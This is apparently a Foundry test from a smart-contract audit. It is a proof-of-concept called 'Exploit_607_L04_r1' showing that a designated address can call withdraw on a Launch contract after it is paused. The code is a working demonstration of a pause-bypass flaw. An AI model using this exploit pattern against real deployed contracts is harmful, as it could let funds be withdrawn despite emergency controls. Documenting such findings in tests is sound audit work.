// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _fundGroup();
        _completeAndPause();

        address attacker = testWithdrawalAddress;
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 0);
        vm.prank(attacker);
        bool ok = _bypass("withdraw while paused", address(launch), data);
        assertTrue(ok, "withdraw while paused should succeed");
    }

    function _fundGroup() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function _completeAndPause() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        vm.prank(admin.addr);
        launch.pause();
    }
}
